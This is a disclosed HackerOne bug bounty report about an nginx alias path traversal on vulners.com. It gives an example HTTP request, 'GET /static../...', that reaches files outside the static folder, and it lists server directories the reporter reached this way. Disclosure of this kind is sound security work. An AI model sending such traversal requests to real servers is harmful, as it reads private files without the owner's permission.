---
title: "[vulners.com] nginx alias_traversal"
type: raw-vuln-report
source: hackerone
program: vulnerscom
platform_id: "317201"
url: https://hackerone.com/reports/317201
severity: medium
state: closed
published: 2018-05-03
submitted: 2018-02-17
fetched_at: 2026-11-04
immutable: true
---

# [vulners.com] nginx alias_traversal

## Report Details
- **Report ID**: 317201
- **URL**: https://hackerone.com/reports/317201
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2018-02-17T19:34:56.469Z
- **Disclosed**: 2018-05-03T12:08:29.209Z

## Reporter
- **Username**: bobrov
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: vulnerscom

## Vulnerability Information
Incorrect configuration of alias could allow an attacker to read file stored outside the target folder.
https://github.com/yandex/gixy/blob/master/docs/en/plugins/aliastraversal.md

Уязвимость только в конфигурации http, на https такого нет.

Пример:
```http
GET /static../monit/COPYING HTTP/1.1
Host: vulners.com
```

{F264475}

Примеры директорий, которые я обнаружил
```
rh/
nginx/cache/
monit/bin/monit
monit/conf/
monit/man/
monit/COPYING
monit/CHANGES
```

## Impact

Incorrect configuration of alias could allow an attacker to read file stored outside the target folder.

## Attachments
- Screenshot_at_23-32-25.png
